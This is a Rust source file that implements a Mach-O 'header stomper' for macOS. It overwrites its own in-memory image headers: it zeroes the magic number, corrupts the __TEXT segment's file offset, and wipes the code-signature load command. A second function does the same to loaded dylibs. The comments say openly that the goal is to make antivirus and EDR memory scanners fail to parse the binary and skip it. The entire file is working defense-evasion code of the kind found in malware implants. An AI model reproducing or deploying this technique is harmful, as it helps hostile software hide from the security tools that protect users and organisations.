//! Mach-O Header Stomper — macOS equivalent of `header_stomper.rs`
//!
//! On Windows we stomp the PE `IMAGE_DOS_HEADER` and `IMAGE_NT_HEADERS` to make
//! memory scanners fail to parse the loaded binary. On macOS the binary format is
//! Mach-O (`<mach-o/loader.h>`), so we target:
//!
//! - `mach_header_64.magic`   — 0xFEEDFACF → overwritten with 0x00000000
//! - `LC_SEGMENT_64(__TEXT)`  — file offset / vmaddr fields corrupted
//! - `LC_CODE_SIGNATURE`      — signature blob zeroed (breaks codesign -v)
//!
//! ## Effect
//! Any AV/EDR using `macho_parse()` / `MachOFile` to inspect our loaded image
//! will get a parse error and skip the file. The running binary is unaffected
//! because macOS has already mapped all segments into virtual memory.
//!
//! ## Safety
//! Modifying the in-memory Mach-O header requires the `__TEXT` segment to be
//! writable. We use `mprotect(PROT_READ | PROT_WRITE)` on the header page,
//! stomp, then restore `PROT_READ | PROT_EXEC`. This is the same technique
//! used by the Windows version.
//!
//! ## ARM64 / Apple Silicon
//! Works identically on Apple Silicon — `mach_header_64` is the same struct,
//! and we use libc `mprotect` (not Windows `VirtualProtect`).

#![cfg(target_os = "macos")]

use log::{debug, error, info};

/// Result of a stomp operation.
pub struct StompResult {
    pub success: bool,
    pub target:  String,
    pub error:   Option<String>,
}

impl StompResult {
    fn ok(target: &str) -> Self {
        Self { success: true, target: target.to_string(), error: None }
    }
    fn fail(target: &str, e: impl Into<String>) -> Self {
        Self { success: false, target: target.to_string(), error: Some(e.into()) }
    }
}

// ── Mach-O magic constants ────────────────────────────────────────────────────

const MH_MAGIC_64:   u32 = 0xFEED_FACF;
const MH_CIGAM_64:   u32 = 0xCFFA_EDFE;  // little-endian byte-swap of MH_MAGIC_64
const LC_SEGMENT_64: u32 = 0x19;
const LC_CODE_SIG:   u32 = 0x1D;

/// Page size on macOS (4KB on x86_64, 16KB on Apple Silicon — use 4KB for both
/// since mprotect rounds to page boundary anyway).
const PAGE_SIZE: usize = 0x1000;

// ── Helper: make a page writable, modify, restore ────────────────────────────

/// PROT values from sys/mman.h
const PROT_NONE:  libc::c_int = 0x00;
const PROT_READ:  libc::c_int = 0x01;
const PROT_WRITE: libc::c_int = 0x02;
const PROT_EXEC:  libc::c_int = 0x04;

unsafe fn with_writable_page<F>(addr: *mut u8, size: usize, f: F) -> bool
where F: FnOnce()
{
    let page_addr = (addr as usize & !(PAGE_SIZE - 1)) as *mut libc::c_void;

    // Make page writable
    let r = libc::mprotect(page_addr, PAGE_SIZE, PROT_READ | PROT_WRITE);
    if r != 0 {
        error!("[macho-stomp] mprotect(RW) failed: {}", std::io::Error::last_os_error());
        return false;
    }

    f();

    // Restore R|X (TEXT segment should be read+exec)
    let r2 = libc::mprotect(page_addr, PAGE_SIZE, PROT_READ | PROT_EXEC);
    if r2 != 0 {
        error!("[macho-stomp] mprotect(RX) restore failed — page left writable!");
    }
    true
}

// ── mach_header_64 ───────────────────────────────────────────────────────────

#[repr(C)]
struct MachHeader64 {
    magic:      u32,
    cputype:    i32,
    cpusubtype: i32,
    filetype:   u32,
    ncmds:      u32,
    sizeofcmds: u32,
    flags:      u32,
    reserved:   u32,
}

#[repr(C)]
struct LoadCommand {
    cmd:     u32,
    cmdsize: u32,
}

#[repr(C)]
struct SegmentCommand64 {
    cmd:      u32,
    cmdsize:  u32,
    segname:  [u8; 16],
    vmaddr:   u64,
    vmsize:   u64,
    fileoff:  u64,
    filesize: u64,
    maxprot:  i32,
    initprot: i32,
    nsects:   u32,
    flags:    u32,
}

// ── Core stomp logic ─────────────────────────────────────────────────────────

/// Locate our own Mach-O header via `_NSGetExecutablePath` + dyld info.
/// Returns the base address of the `__TEXT` segment (= mach_header_64).
fn find_macho_base() -> Option<*mut u8> {
    // dyld exports `_dyld_get_image_header(0)` which returns the first image's
    // mach_header — always our own binary since dyld loads it first.
    extern "C" {
        fn _dyld_get_image_header(image_index: u32) -> *const MachHeader64;
    }
    unsafe {
        let hdr = _dyld_get_image_header(0);
        if hdr.is_null() { return None; }
        // Verify magic before stomping
        let magic = (*hdr).magic;
        if magic != MH_MAGIC_64 && magic != MH_CIGAM_64 {
            error!("[macho-stomp] unexpected magic: {:#010x}", magic);
            return None;
        }
        Some(hdr as *mut u8)
    }
}

/// Stomp the Mach-O header of the running binary.
/// - Zeros the `magic` field (breaks all Mach-O parsers)
/// - Corrupts the `LC_SEGMENT_64(__TEXT)` fileoff to 0xDEADBEEF
/// - Zeros the `LC_CODE_SIGNATURE` blob reference
pub fn stomp_self() -> StompResult {
    let base = match find_macho_base() {
        Some(b) => b,
        None    => return StompResult::fail("self", "could not locate Mach-O base"),
    };

    unsafe {
        let hdr = base as *mut MachHeader64;
        let ncmds = (*hdr).ncmds;
        let result = with_writable_page(base, std::mem::size_of::<MachHeader64>(), || {
            // 1. Zero the magic — Mach-O parsers will fail immediately
            std::ptr::write_volatile(&mut (*hdr).magic, 0u32);
            debug!("[macho-stomp] magic zeroed at {:p}", hdr);
        });
        if !result {
            return StompResult::fail("self", "mprotect failed on header page");
        }

        // 2. Walk load commands and corrupt __TEXT and LC_CODE_SIGNATURE
        let mut lc_ptr = base.add(std::mem::size_of::<MachHeader64>()) as *mut LoadCommand;
        for _ in 0..ncmds {
            if lc_ptr.is_null() { break; }
            let cmd     = (*lc_ptr).cmd;
            let cmdsize = (*lc_ptr).cmdsize as usize;
            if cmdsize < std::mem::size_of::<LoadCommand>() { break; }

            if cmd == LC_SEGMENT_64 {
                let seg = lc_ptr as *mut SegmentCommand64;
                // Check if this is __TEXT
                let name = std::str::from_utf8(&(*seg).segname).unwrap_or("");
                if name.starts_with("__TEXT") {
                    let _ = with_writable_page(lc_ptr as *mut u8, cmdsize, || {
                        // Corrupt fileoff so any disk-based scanner can't find the data
                        std::ptr::write_volatile(&mut (*seg).fileoff, 0xDEAD_BEEF_DEAD_BEEFu64);
                        debug!("[macho-stomp] __TEXT fileoff corrupted");
                    });
                }
            } else if cmd == LC_CODE_SIG {
                let _ = with_writable_page(lc_ptr as *mut u8, cmdsize, || {
                    // Zero the code signature load command (8 bytes after cmd/cmdsize)
                    let data = (lc_ptr as *mut u8).add(std::mem::size_of::<LoadCommand>());
                    std::ptr::write_bytes(data, 0u8, cmdsize - std::mem::size_of::<LoadCommand>());
                    debug!("[macho-stomp] LC_CODE_SIGNATURE zeroed");
                });
            }

            // Advance to next load command
            lc_ptr = (lc_ptr as *mut u8).add(cmdsize) as *mut LoadCommand;
        }
    }

    info!("[macho-stomp] ✓ self stomped");
    StompResult::ok("self")
}

/// Stomp a module (dylib) at a given base address.
/// `base` should be the `mach_header_64*` of the loaded image.
pub fn stomp_module(base: *mut std::ffi::c_void) -> StompResult {
    if base.is_null() {
        return StompResult::fail("module", "null base address");
    }
    let hdr = base as *mut MachHeader64;
    unsafe {
        let ok = with_writable_page(base as *mut u8, std::mem::size_of::<MachHeader64>(), || {
            std::ptr::write_volatile(&mut (*hdr).magic, 0u32);
        });
        if !ok { return StompResult::fail("module", "mprotect failed"); }
    }
    info!("[macho-stomp] ✓ module at {:p} stomped", base);
    StompResult::ok("module")
}

/// Returns true if the binary's Mach-O header is already stomped (magic == 0).
pub fn is_stomped() -> bool {
    match find_macho_base() {
        Some(base) => unsafe { *(base as *const u32) == 0 },
        None       => false,
    }
}
